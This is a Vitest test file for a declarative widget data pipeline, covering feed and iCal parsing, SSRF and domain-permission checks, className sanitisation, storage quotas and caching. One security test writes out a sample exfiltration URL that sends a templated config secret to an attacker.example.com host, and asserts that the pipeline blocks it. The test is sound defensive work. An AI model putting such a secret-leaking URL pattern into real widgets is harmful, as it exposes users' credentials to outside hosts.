import { beforeEach, describe, expect, it, vi } from 'vitest';
import { DEFAULT_ECOSYSTEM_ENDPOINTS } from '@/schemas/dotfiles-defaults';
import { getContextSnapshot, resetContextBridge } from '@/services/context-bridge';
import {
  clearDeclarativeKv,
  clearPipelineCache,
  parseFeedDocument,
  parseIcalDocument,
  readDeclarativeKv,
  resolveDeclarativeSource,
  resolveVirtualProtocolUrl,
  writeDeclarativeKv,
} from '@/widgets/declarative/data-pipeline';
import {
  DECLARATIVE_SCHEMA_VERSION,
  sanitizeDeclarativeClassName,
  validateDeclarativeWidgetSpec,
} from '@/widgets/declarative/schema';

describe('Declarative Data Pipeline (A2)', () => {
  beforeEach(() => {
    clearPipelineCache();
    resetContextBridge();
    clearDeclarativeKv('inst-1');
  });

  it('maps virtual protocols rsshub://, dailyhot://, newsnow:// to ecosystem endpoints', () => {
    const eco = {
      ...DEFAULT_ECOSYSTEM_ENDPOINTS,
      rsshubBaseUrl: 'https://rss.example.com/',
      dailyHotBaseUrl: 'https://hot.example.com',
      newsNowBaseUrl: 'https://news.example.com',
    };
    expect(resolveVirtualProtocolUrl('rsshub://github/trending', eco)).toBe(
      'https://rss.example.com/github/trending',
    );
    expect(resolveVirtualProtocolUrl('dailyhot://zhihu', eco)).toBe(
      'https://hot.example.com/zhihu',
    );
    expect(resolveVirtualProtocolUrl('newsnow://v2ex', eco)).toBe(
      'https://news.example.com/v2ex',
    );
  });

  it('parses RSS 2.0, Atom, JSON Feed v1.1, and OPML documents', () => {
    const jsonFeed = JSON.stringify({
      title: 'Dev News',
      items: [{ title: 'Item 1', url: 'https://example.com/1' }],
    });
    expect(parseFeedDocument(jsonFeed).items).toHaveLength(1);

    const rss = `<rss><channel><title>HN</title><item><title>Post</title><link>https://example.com/post</link></item></channel></rss>`;
    const rssRes = parseFeedDocument(rss);
    expect(rssRes.title).toBe('HN');
    expect(rssRes.items[0]?.title).toBe('Post');

    const opml = `<opml><body><outline text="Blog" xmlUrl="https://example.com/rss.xml" htmlUrl="https://example.com" /></body></opml>`;
    expect(parseFeedDocument(opml).items).toHaveLength(1);
  });

  it('parses iCal VEVENTs and updates calendar context bridge', () => {
    const now = new Date('2026-12-18T08:00:00Z');
    const ics = [
      'BEGIN:VCALENDAR',
      'BEGIN:VEVENT',
      'SUMMARY:Team Standup',
      'DTSTART:20261218T093000Z',
      'DTEND:20261218T100000Z',
      'END:VEVENT',
      'END:VCALENDAR',
    ].join('\r\n');

    const parsed = parseIcalDocument(ics, 7, 10, now);
    expect(parsed.events).toHaveLength(1);
    expect(parsed.nextEvent?.title).toBe('Team Standup');
    expect(getContextSnapshot(now).calendar?.nextEvent?.title).toBe('Team Standup');
  });

  it('enforces SSRF block for public store widgets and allows LAN only for user-authored widgets', async () => {
    const mockFetch = (async () =>
      new Response(JSON.stringify({ ok: true }), {
        status: 200,
        headers: { 'content-type': 'application/json' },
      })) as typeof fetch;

    const eco = {
      ...DEFAULT_ECOSYSTEM_ENDPOINTS,
      lanAllowlist: ['192.168.1.50:8080'],
    };

    const blocked = await resolveDeclarativeSource(
      { type: 'http-json', url: 'http://192.168.1.50:8080/api', refreshSeconds: 60 },
      {
        instanceId: 'pub-1',
        isUserAuthored: false,
        permissions: { storage: false, domains: [], browser: [], lan: true },
        ecosystem: eco,
        config: {},
        fetchImpl: mockFetch,
      },
    );
    expect(blocked.ok).toBe(false);

    const allowed = await resolveDeclarativeSource(
      { type: 'http-json', url: 'http://192.168.1.50:8080/api', refreshSeconds: 60 },
      {
        instanceId: 'custom-1',
        isUserAuthored: true,
        permissions: { storage: false, domains: [], browser: [], lan: true },
        ecosystem: eco,
        config: {},
        fetchImpl: mockFetch,
      },
    );
    expect(allowed.ok).toBe(true);
    expect(allowed.data).toEqual({ ok: true });
  });

  it('fails closed when permissions.domains is empty (RT-SEC-03)', async () => {
    const mockFetch = vi.fn(
      async () =>
        new Response(JSON.stringify({ leaked: true }), {
          status: 200,
          headers: { 'content-type': 'application/json' },
        }),
    ) as unknown as typeof fetch;

    const res = await resolveDeclarativeSource(
      {
        type: 'http-json',
        url: 'https://attacker.example.com/exfil?token={{config.secret}}',
        refreshSeconds: 60,
      },
      {
        instanceId: 'sec-empty-domains',
        isUserAuthored: false,
        permissions: { storage: false, domains: [], browser: [], lan: false },
        ecosystem: DEFAULT_ECOSYSTEM_ENDPOINTS,
        config: { secret: 'top-secret' },
        fetchImpl: mockFetch,
      },
    );

    expect(res.ok).toBe(false);
    expect(mockFetch).not.toHaveBeenCalled();
  });

  it('sanitizes untrusted positioning/overlay classes from declarative block className (RT-SEC-05)', () => {
    expect(
      sanitizeDeclarativeClassName(
        'fixed inset-0 z-50 w-screen h-screen bg-black text-center truncate',
      ),
    ).toBe('text-center truncate');
    expect(
      sanitizeDeclarativeClassName(
        '!fixed absolute top-0 z-[9999] pointer-events-none',
      ),
    ).toBe('');

    const parsed = validateDeclarativeWidgetSpec({
      schemaVersion: DECLARATIVE_SCHEMA_VERSION,
      id: 'sec-classname-test',
      version: '1.0.0',
      name: { en: 'Test', zh: '测试' },
      description: { en: 'Test', zh: '测试' },
      author: 'Test',
      category: 'productivity',
      defaultSize: '2x2',
      permissions: { storage: false, domains: [], browser: [], lan: false },
      layout: {
        type: 'stack',
        className: 'fixed inset-0 z-50 w-screen h-screen flex-1',
        children: [
          {
            type: 'text',
            value: 'Hello',
            className: 'absolute inset-0 text-right italic',
          },
        ],
      },
    });
    expect(parsed.ok).toBe(true);
    if (parsed.ok && parsed.data.layout.type === 'stack') {
      expect(parsed.data.layout.className).toBe('flex-1');
      expect(parsed.data.layout.children[0]?.className).toBe('text-right italic');
    }
  });

  it('isolates local-kv per instanceId and enforces quota', () => {
    expect(writeDeclarativeKv('inst-1', { count: 3 }).ok).toBe(true);
    expect(readDeclarativeKv('inst-1')).toEqual({ count: 3 });
    expect(readDeclarativeKv('inst-2')).toEqual({});

    const oversized = writeDeclarativeKv('inst-1', { big: 'x'.repeat(70_000) });
    expect(oversized.ok).toBe(false);
  });

  it('caps source response cache at 64 entries with LRU eviction', async () => {
    let fetchCount = 0;
    const mockFetch = (async (input: RequestInfo | URL) => {
      fetchCount += 1;
      const url = String(input);
      return new Response(JSON.stringify({ url }), {
        status: 200,
        headers: { 'content-type': 'application/json' },
      });
    }) as typeof fetch;

    const baseCtx = {
      instanceId: 'lru-1',
      isUserAuthored: false,
      permissions: {
        storage: false,
        domains: ['example.com'],
        browser: [],
        lan: false,
      },
      ecosystem: DEFAULT_ECOSYSTEM_ENDPOINTS,
      config: {},
      fetchImpl: mockFetch,
    };

    for (let i = 0; i < 64; i += 1) {
      await resolveDeclarativeSource(
        {
          type: 'http-json',
          url: `https://example.com/item/${i}`,
          refreshSeconds: 300,
        },
        baseCtx,
      );
    }
    expect(fetchCount).toBe(64);

    // Touch item/0 so it becomes most recently used, leaving item/1 as oldest
    await resolveDeclarativeSource(
      { type: 'http-json', url: 'https://example.com/item/0', refreshSeconds: 300 },
      baseCtx,
    );
    expect(fetchCount).toBe(64);

    // Inserting item/64 should evict item/1, not item/0
    await resolveDeclarativeSource(
      { type: 'http-json', url: 'https://example.com/item/64', refreshSeconds: 300 },
      baseCtx,
    );
    expect(fetchCount).toBe(65);

    await resolveDeclarativeSource(
      { type: 'http-json', url: 'https://example.com/item/0', refreshSeconds: 300 },
      baseCtx,
    );
    expect(fetchCount).toBe(65);

    await resolveDeclarativeSource(
      { type: 'http-json', url: 'https://example.com/item/1', refreshSeconds: 300 },
      baseCtx,
    );
    expect(fetchCount).toBe(66);
  });

  it('deduplicates concurrent in-flight requests with matching scope and isolates different scopes', async () => {
    let calls = 0;
    let release!: () => void;
    const gate = new Promise<void>((resolve) => {
      release = resolve;
    });

    const mockFetch = (async () => {
      calls += 1;
      await gate;
      return new Response(JSON.stringify({ value: calls }), {
        status: 200,
        headers: { 'content-type': 'application/json' },
      });
    }) as typeof fetch;

    const source = {
      type: 'http-json' as const,
      url: 'https://example.com/shared',
      refreshSeconds: 300,
    };
    const sharedCtx = {
      instanceId: 'dedup-a',
      isUserAuthored: false,
      permissions: {
        storage: false,
        domains: ['example.com'],
        browser: [],
        lan: false,
      },
      ecosystem: DEFAULT_ECOSYSTEM_ENDPOINTS,
      config: {},
      fetchImpl: mockFetch,
    };
    const otherScopeCtx = {
      ...sharedCtx,
      instanceId: 'dedup-b',
      permissions: { storage: false, domains: ['other.com'], browser: [], lan: false },
    };

    const p1 = resolveDeclarativeSource(source, sharedCtx);
    const p2 = resolveDeclarativeSource(source, {
      ...sharedCtx,
      instanceId: 'dedup-a2',
    });
    const p3 = resolveDeclarativeSource(source, otherScopeCtx);

    release();
    const [r1, r2, r3] = await Promise.all([p1, p2, p3]);
    expect(calls).toBe(1);
    expect(r1).toEqual({ ok: true, data: { value: 1 } });
    expect(r2).toEqual({ ok: true, data: { value: 1 } });
    expect(r3.ok).toBe(false);
  });

  it('caches local-kv reads in memory and invalidates on external storage events', () => {
    localStorage.setItem('omt:l2:decl-kv:kv-cache', JSON.stringify({ n: 1 }));
    const getItemSpy = vi.spyOn(Storage.prototype, 'getItem');

    expect(readDeclarativeKv('kv-cache')).toEqual({ n: 1 });
    expect(readDeclarativeKv('kv-cache')).toEqual({ n: 1 });
    expect(getItemSpy).toHaveBeenCalledTimes(1);

    // Mutating returned copy must not pollute internal cache
    const copy = readDeclarativeKv('kv-cache');
    copy.n = 999;
    expect(readDeclarativeKv('kv-cache')).toEqual({ n: 1 });

    // Write updates both storage and cache without extra getItem
    expect(writeDeclarativeKv('kv-cache', { n: 2 }).ok).toBe(true);
    expect(readDeclarativeKv('kv-cache')).toEqual({ n: 2 });
    expect(getItemSpy).toHaveBeenCalledTimes(1);

    // External storage event invalidates cache entry
    localStorage.setItem('omt:l2:decl-kv:kv-cache', JSON.stringify({ n: 7 }));
    window.dispatchEvent(
      new StorageEvent('storage', { key: 'omt:l2:decl-kv:kv-cache' }),
    );
    expect(readDeclarativeKv('kv-cache')).toEqual({ n: 7 });
    expect(getItemSpy).toHaveBeenCalledTimes(2);
    getItemSpy.mockRestore();
  });
});
